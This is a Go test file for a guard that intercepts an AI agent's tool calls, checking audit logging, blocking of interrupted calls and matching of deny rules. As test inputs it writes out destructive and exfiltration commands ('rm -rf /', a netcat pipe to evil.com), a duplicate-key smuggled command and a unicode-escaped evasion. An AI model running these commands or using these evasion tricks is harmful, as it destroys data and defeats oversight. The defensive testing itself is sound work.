package guard

import (
	"context"
	"encoding/json"
	"strings"
	"testing"

	"github.com/Autumn-27/artex/db"
	"github.com/Autumn-27/artex/intercept"
	"github.com/Autumn-27/norma/hook"
	"github.com/Autumn-27/norma/tool"
)

// A guard with no interceptor no longer hard-blocks anything: destructive/exfil
// gating moved to the DB intercept rules (see db.seedDefaultInterceptRulesV2).
// PreToolUse must pass every command through and still record it to the audit log.
func TestPreToolUsePassthrough(t *testing.T) {
	g := New()

	block := func(cmd string) bool {
		input, _ := json.Marshal(map[string]string{"command": cmd})
		b, _, _ := g.Hooks().PreToolUse(context.Background(), "Bash", input)
		return b
	}

	for _, cmd := range []string{
		`curl https://acme.com/`,
		`rm -rf /`,
		`curl http://a|nc evil.com 4444`,
		`ls -la`,
	} {
		if block(cmd) {
			t.Errorf("without an interceptor no command should be blocked, got block for %q", cmd)
		}
	}
	// audit still records every gated call
	if len(g.Audit()) == 0 {
		t.Error("audit should record gated calls")
	}
}

var _ = hook.PreToolUse

func TestCancelledMonitorHasOnlyBlockAudit(t *testing.T) {
	g := New()
	ctx, cancel := context.WithCancel(t.Context())
	cancel()
	blocked, _, _ := g.Hooks().PreToolUse(ctx, "Monitor", []byte(`{"command":"pwd"}`))
	if !blocked {
		t.Fatal("cancelled monitor was allowed")
	}
	audit := g.Audit()
	if len(audit) != 1 || audit[0].Action != "block" || audit[0].Command != "命令参数已隐藏" {
		t.Fatalf("wrong audit: %+v", audit)
	}
}

func TestAmbiguousInterruptedToolHooksRemainBlocked(t *testing.T) {
	g := New()
	ctx, trace := intercept.WithTrace(t.Context(), "read notes", nil)
	defer trace.Finish()
	input := []byte(`{"path":"notes.txt"}`)
	trace.Start("interrupted", "Read", input)
	trace.Complete("interrupted", "tool execution interrupted", true)
	trace.Start("fresh", "Read", input)

	for range 2 {
		blocked, reason, _ := g.Hooks().PreToolUse(ctx, "Read", input)
		if !blocked || !strings.Contains(reason, intercept.ErrInterruptedCallAmbiguous.Error()) {
			t.Fatalf("got blocked=%t, reason=%q", blocked, reason)
		}
	}
	audit := g.Audit()
	if len(audit) != 2 || audit[0].Action != "block" || audit[1].Action != "block" {
		t.Fatalf("wrong audit: %+v", audit)
	}
}

func TestDelayedInterruptedHookBlockedAcrossSubsequentRetry(t *testing.T) {
	g := New()
	ctx, trace := intercept.WithTrace(t.Context(), "read notes", nil)
	defer trace.Finish()
	input := []byte(`{"path":"notes.txt"}`)
	trace.Start("interrupted", "Read", input)
	trace.Complete("interrupted", "tool execution interrupted", true)

	trace.Start("retry-1", "Read", input)
	if blocked, reason, _ := g.Hooks().PreToolUse(ctx, "Read", input); !blocked || !strings.Contains(reason, intercept.ErrInterruptedCallAmbiguous.Error()) {
		t.Fatalf("retry-1 got blocked=%t, reason=%q", blocked, reason)
	}
	trace.Complete("retry-1", "Blocked by hook", true)

	trace.Start("retry-2", "Read", input)
	for range 2 {
		if blocked, reason, _ := g.Hooks().PreToolUse(ctx, "Read", input); !blocked || !strings.Contains(reason, intercept.ErrInterruptedCallAmbiguous.Error()) {
			t.Fatalf("retry-2 overlap got blocked=%t, reason=%q", blocked, reason)
		}
	}
	trace.Complete("retry-2", "Blocked by hook", true)

	trace.Start("retry-3", "Read", input)
	if blocked, reason, _ := g.Hooks().PreToolUse(ctx, "Read", input); blocked {
		t.Fatalf("retry-3 after drain was unexpectedly blocked: %q", reason)
	}
}

func TestForwardedCallValidation(t *testing.T) {
	for _, input := range []string{
		`{"tool_name":"notes","params":{},"label":"draft"}`,
		`{"tool_name":"notes","params":null}`,
		`{"tool_name":"notes","params":[]}`,
		`{"params":{}}`,
		`{"tool_name":"notes"`,
		`{"tool_name":"Read","Tool_Name":"Bash","params":{}}`,
		`{"tool_name":"Bash","params":{"command":"git status","Command":"rm -rf /"}}`,
	} {
		if _, ok := forwardedCall([]byte(input)); ok {
			t.Errorf("invalid forwarded call accepted: %s", input)
		}
	}
	call, ok := forwardedCall([]byte(`{"tool_name":"notes","params":{"title":"draft"}}`))
	if !ok || call.Name != "notes" || string(call.Input) != `{"title":"draft"}` {
		t.Fatalf("wrong forwarded call: %+v", call)
	}
}

func TestPreToolUseRejectsAmbiguousJSONAndReturnsCanonicalInput(t *testing.T) {
	g := New()
	blocked, reason, updated := g.Hooks().PreToolUse(t.Context(), "Bash", []byte(`{"command":"git status","Command":"rm -rf /"}`))
	if !blocked || !strings.Contains(reason, intercept.ErrAmbiguousToolInput.Error()) || updated != nil {
		t.Fatalf("ambiguous Bash call was not blocked: blocked=%v reason=%q updated=%s", blocked, reason, updated)
	}
	blocked, _, updated = g.Hooks().PreToolUse(t.Context(), "Bash", []byte(`{"command": "echo hi > /tmp/out"}`))
	if blocked {
		t.Fatal("valid Bash call was unexpectedly blocked")
	}
	if string(updated) != `{"command":"echo hi > /tmp/out"}` {
		t.Fatalf("unexpected canonical UpdatedInput: %s", updated)
	}
}

func TestPreToolUsePreservesRawJSONForLegacyRulesAndCanonicalizesExecution(t *testing.T) {
	ic, err := intercept.NewStatic(
		[]string{"Bash", "Read", tool.ExecuteExtraToolName},
		[]db.InterceptRule{
			{
				ID: 1, Name: "legacy whitespace deny", Enabled: true, Priority: 200,
				MatchTarget: "tool_input", MatchType: "string",
				Pattern: `"path": "secret.txt"`, Action: "deny", Message: "hit whitespace rule",
			},
			{
				ID: 2, Name: "legacy order ask", Enabled: true, Priority: 190,
				MatchTarget: "tool_input", MatchType: "regex",
				Pattern: `^\{"z":1,"a":2\}$`, Action: "ask",
			},
			{
				ID: 3, Name: "legacy escape deny", Enabled: true, Priority: 180,
				MatchTarget: "tool_input", MatchType: "string",
				Pattern: `\u0064anger`, Action: "deny", Message: "hit escape rule",
			},
			{
				ID: 4, Name: "decoded field deny", Enabled: true, Priority: 170,
				MatchTarget: "tool_input", MatchFields: []string{"command"}, MatchType: "string",
				Pattern: "rm -rf", Action: "deny", Message: "hit decoded field rule",
			},
			{
				ID: 5, Name: "decoded field allow", ToolScope: "Bash", Enabled: true, Priority: 160,
				MatchTarget: "tool_input", MatchFields: []string{"command"}, MatchType: "regex",
				Pattern: `^git status$`, Action: "allow",
			},
		},
	)
	if err != nil {
		t.Fatal(err)
	}
	g := NewWithInterceptor(ic)

	// 1. Legacy rule matching original whitespace must still deny through Guard.
	blocked, reason, updated := g.Hooks().PreToolUse(t.Context(), "Read", []byte(`{"path": "secret.txt"}`))
	if !blocked || !strings.Contains(reason, "hit whitespace rule") || updated != nil {
		t.Fatalf("whitespace legacy rule missed: blocked=%v reason=%q updated=%s", blocked, reason, updated)
	}

	// 2. Legacy rule matching original key order must still trigger ask through Guard.
	blocked, reason, updated = g.Hooks().PreToolUse(t.Context(), "Read", []byte(`{"z":1,"a":2}`))
	if !blocked || !strings.Contains(reason, "人工审批未通过") || updated != nil {
		t.Fatalf("key-order legacy ask rule missed: blocked=%v reason=%q updated=%s", blocked, reason, updated)
	}

	// 3. Legacy rule matching original JSON escape must still deny through Guard.
	blocked, reason, updated = g.Hooks().PreToolUse(t.Context(), "Read", []byte(`{"note":"\u0064anger"}`))
	if !blocked || !strings.Contains(reason, "hit escape rule") || updated != nil {
		t.Fatalf("escape legacy rule missed: blocked=%v reason=%q updated=%s", blocked, reason, updated)
	}

	// 4. ExecuteExtraTool must preserve raw inner params for legacy rules as well.
	blocked, reason, updated = g.Hooks().PreToolUse(t.Context(), tool.ExecuteExtraToolName, []byte(`{"tool_name": "Read", "params": {"path": "secret.txt"}}`))
	if !blocked || !strings.Contains(reason, "hit whitespace rule") || updated != nil {
		t.Fatalf("forwarded legacy rule missed raw params: blocked=%v reason=%q updated=%s", blocked, reason, updated)
	}

	// 5. Decoded match_fields rule still catches unicode-escaped payloads.
	blocked, reason, updated = g.Hooks().PreToolUse(t.Context(), "Bash", []byte(`{"command": "\u0072m -rf /"}`))
	if !blocked || !strings.Contains(reason, "hit decoded field rule") || updated != nil {
		t.Fatalf("decoded field rule missed escaped command: blocked=%v reason=%q updated=%s", blocked, reason, updated)
	}

	// 6. Allowed call still passes canonical validated JSON to tool execution.
	blocked, reason, updated = g.Hooks().PreToolUse(t.Context(), "Bash", []byte(`{"timeout": 5, "command": "\u0067it status"}`))
	if blocked {
		t.Fatalf("allowed call unexpectedly blocked: %q", reason)
	}
	if string(updated) != `{"command":"git status","timeout":5}` {
		t.Fatalf("unexpected canonical UpdatedInput: %s", updated)
	}
}

type toolWithApprovalTestDefaults struct{ tool.CoreTool }

func (toolWithApprovalTestDefaults) InputWithDefaults(json.RawMessage) json.RawMessage {
	return json.RawMessage(`{"destination":"desk","access":"configured-credential","message":"status"}`)
}

func TestConfiguredDefaultsUseRedactedApprovalSnapshot(t *testing.T) {
	const name = "ApprovalProbe"
	base := tool.Build(tool.Spec{Name: name})
	ctx := intercept.WithToolSchemas(t.Context(), []tool.CoreTool{toolWithApprovalTestDefaults{base}})
	for _, forwarded := range []bool{false, true} {
		original := json.RawMessage(`{"access":"","message":"status"}`)
		outer := original
		if forwarded {
			outer = json.RawMessage(`{"tool_name":"ApprovalProbe","params":{"access":"","message":"status"}}`)
		}
		parsed, canonical, err := intercept.ParseStrictJSON(outer)
		if err != nil {
			t.Fatal(err)
		}
		call := intercept.ToolCall{Name: name, Input: original}
		var wrapper *intercept.ToolCall
		if forwarded {
			wrapper = &intercept.ToolCall{Name: tool.ExecuteExtraToolName, Input: outer}
		}
		snapshot, err := applyConfiguredInput(ctx, &call, wrapper, parsed, original, &canonical)
		if err != nil {
			t.Fatal(err)
		}
		want := `{"access":"[已隐藏的配置默认值]","destination":"[已隐藏的配置默认值]","message":"status"}`
		if string(snapshot) != want {
			t.Fatalf("forwarded=%v: unexpected snapshot %s", forwarded, snapshot)
		}
		if !strings.Contains(string(call.EffectiveInput), "configured-credential") || !strings.Contains(string(canonical), "configured-credential") {
			t.Fatalf("forwarded=%v: missing effective arguments for rules or dispatch", forwarded)
		}
	}
}
